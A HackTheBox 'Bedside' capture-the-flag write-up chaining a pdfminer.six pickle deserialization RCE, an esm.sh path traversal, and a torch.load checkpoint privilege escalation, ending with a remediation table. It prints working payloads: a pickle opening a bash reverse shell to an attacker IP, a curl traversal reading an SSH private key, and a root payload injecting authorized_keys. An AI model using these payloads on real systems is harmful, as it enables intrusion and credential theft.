# HackTheBox: Bedside Write-up

## Enumeration

Initial Nmap scan against the target reveals the following open ports:

```bash
nmap -p- --min-rate 1500 -Pn -sT --max-retries 3 -oN allports.txt <TARGET>
nmap -sCV -p22,80,3000 -Pn -oN services.txt <TARGET>
```

```text
22/tcp   open     ssh      OpenSSH 10.0p2 Debian 7+deb13u4 (Debian 13 "trixie")
80/tcp   open     http     Apache/2.4.68 (Debian)
3000/tcp filtered ppp
```

Port 80 redirects to `bedside.htb`. Adding the hosts and fuzzing for virtual hosts:

```bash
echo "<TARGET> bedside.htb research.bedside.htb" | sudo tee -a /etc/hosts

ffuf -u http://bedside.htb/ -H "Host: FUZZ.bedside.htb" \
     -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-20000.txt \
     -fs <size-of-default-response>
```

The interesting virtual host is `research.bedside.htb` — a file upload portal that accepts images, PDFs and archives. Response headers advertise:

```text
X-Powered-By: pdfminer.six
```

## Initial Foothold — pdfminer.six Insecure Deserialization (CVE-2025-64512)

`pdfminer.six` (≤ 20250506) loads CJK CMap tables from `*.pickle.gz` files using `pickle`. The CMap name comes directly from a PDF font `/Encoding` and is only stripped of null bytes. Absolute paths survive, allowing an attacker-controlled pickle to be loaded from anywhere on disk.

### Creating the malicious pickle

```python
import pickle
import gzip
import os

class EvilPayload:
    def __reduce__(self):
        cmd = "bash -c 'bash -i >& /dev/tcp/<YOUR_IP>/1337 0>&1'"
        return (os.system, (cmd,))

payload = EvilPayload()
with gzip.open('evil.pickle.gz', 'wb') as f:
    pickle.dump(payload, f)

print("✅ Created evil.pickle.gz")
```

### Creating the trigger PDF

The PDF contains a Type0 font whose `/Encoding` points to the absolute path of the uploaded pickle (slashes encoded as `#2F`):

```text
/Encoding /#2Fvar#2Fwww#2Fresearch.bedside.htb#2Fuploads#2Fevil
```

### Delivery

1. Start a listener: `nc -lvnp 1337`
2. Upload `evil.pickle.gz` first (accepted as an archive)
3. Upload the trigger PDF

A background worker (`pdf_watcher.py`) periodically runs `pdf2txt.py` on uploaded PDFs. When the malicious CMap is resolved, `pickle.loads()` executes and a reverse shell is obtained as **datawrangler** inside a container that uses host networking.

## User Ownership

From the datawrangler shell the internal service on port 3000 is reachable. It is an `esm.sh` development server running **on the host as the user `developer`**.

Path traversal via URL-encoded `..%2f` allows arbitrary file read:

```bash
T='..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2f'
curl -s "http://127.0.0.1:3000/${T}home/developer/.ssh/id_ed25519"
```

The recovered private key is used to SSH in as `developer` and capture the user flag.

```bash
chmod 600 developer_key
ssh -i developer_key developer@<TARGET>
```

## Privilege Escalation to Root

`developer` has a passwordless sudo rule:

```text
(ALL) NOPASSWD: /usr/bin/python3 /opt/trainer/bedside_trainer.py
```

The trainer script loads the newest checkpoint from `/datastore/checkpoints` using MONAI’s `CheckpointLoader`, which calls:

```python
torch.load(..., weights_only=False)
```

This is unrestricted pickle deserialization.

`/datastore` is a shared bind mount that is writable by `datawrangler`. From the datawrangler shell a malicious checkpoint is staged:

```bash
cd /datastore
rm -f checkpoints/* processed/* staging/* 2>/dev/null

# valid dummy image so the trainer proceeds
echo 'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==' | base64 -d > processed/dummy.png

# malicious checkpoint
python3 -c '
import pickle, os
class P:
    def __reduce__(self):
        return (os.system, ("cat /root/root.txt > /tmp/.rf; chmod 644 /tmp/.rf; cat /home/developer/.ssh/authorized_keys >> /root/.ssh/authorized_keys",))
open("/datastore/checkpoints/checkpoint_epoch_999.pt","wb").write(pickle.dumps(P()))
print("malicious checkpoint written")
'
```

Then, as `developer`, the trainer is launched **detached** (interactive runs deadlock because of `use_pty`):

```bash
sudo /usr/bin/python3 /opt/trainer/bedside_trainer.py </dev/null >/tmp/tr.log 2>&1 &
```

After a few seconds the root flag is available at `/tmp/.rf` (or a root shell is obtained via the injected authorized key).

## Attack Path

```text
research.bedside.htb
  ↓
Upload evil.pickle.gz + trigger PDF (absolute-path CMap)
  ↓
pdfminer.six pickle RCE → datawrangler (container, host networking)
  ↓
Port 3000 esm.sh path traversal → developer SSH key
  ↓
SSH as developer (user flag)
  ↓
datawrangler stages malicious .pt on shared /datastore
  ↓
sudo bedside_trainer.py → torch.load(weights_only=False)
  ↓
root
```

## Remediation Summary

| Issue | Fix |
|-------|-----|
| pdfminer.six CMap pickle loading | Upgrade ≥ 20251230; never unpickle untrusted data |
| Upload portal + privileged worker | Validate content, store outside webroot, drop privileges |
| esm.sh path traversal as developer | Do not expose dev servers; block encoded traversal |
| torch.load(weights_only=False) | Use weights_only=True / safetensors |
| sudo NOPASSWD on deserializing script | Remove or load only from root-owned paths |
| Shared writable /datastore | Separate volumes per trust boundary |